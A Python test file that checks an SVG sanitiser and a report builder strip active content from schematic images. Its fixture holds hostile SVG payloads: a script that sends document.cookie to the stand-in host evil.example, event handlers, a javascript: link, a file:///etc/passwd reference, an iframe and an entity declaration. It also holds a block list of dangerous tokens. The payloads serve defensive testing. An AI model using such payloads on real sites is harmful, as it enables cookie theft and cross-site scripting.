from circuit_council.report.svgsafe import sanitize_svg

EVIL = """<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 10 10" onload="alert(1)">
<script>fetch('http://evil.example/'+document.cookie)</script>
<path d="M 0 0 L 10 10" style="stroke:black;fill:none" onclick="x()"/>
<a xlink:href="javascript:alert(2)"><text x="1" y="2">R1 1k</text></a>
<image href="file:///etc/passwd"/><foreignObject><iframe src="http://evil.example"/></foreignObject>
<circle cx="1" cy="1" r="1" style="fill:url(http://evil.example/x)"/>
<text x="1" y="5">C1 &lt;100n&gt;</text>
</svg>"""


def test_svg_sanitiser_keeps_drawing_and_drops_active_content():
    out = sanitize_svg(EVIL)
    assert out.startswith('<svg xmlns="http://www.w3.org/2000/svg"') and "<path" in out and "C1 &lt;100n&gt;" in out
    for bad in ("script", "onload", "onclick", "javascript", "xlink", "href", "image", "foreignObject", "iframe", "url(", "evil"):
        assert bad not in out, bad
    assert sanitize_svg("<svg><!DOCTYPE x [<!ENTITY a 'b'>]></svg>") == "" and sanitize_svg("not svg") == ""


def test_paper_shows_schematics_through_img_and_copies_them_sanitised(tmp_path):
    from circuit_council.domain.circuit import CircuitVersion
    from circuit_council.domain.state import RunState
    from circuit_council.report.paper import build_paper

    svg = tmp_path / "s.svg"
    svg.write_text(EVIL, encoding="utf-8")
    v = CircuitVersion(round=1, agent="agent1", kind="proposal", label="RC", approach="a", rationale="r", netlist="* x\nR1 a 0 1k\n", netlist_hash="h", schematic_svg=str(svg))
    st = RunState(run_id="r1", request="RC low-pass", personas=["agent1", "agent2"], versions={v.id: v}, final_version_id=v.id, status="unresolved")
    paths = build_paper(st, tmp_path / "paper", pdf=False)
    html = (tmp_path / "paper" / "report.html").read_text(encoding="utf-8")
    assert '<img class="schematic" src="figures/final_schematic.svg"' in html and "<script" not in html and "onload" not in html
    copied = (tmp_path / "paper" / "figures" / "final_schematic.svg").read_text(encoding="utf-8")
    assert "script" not in copied and "<path" in copied and paths["html"]
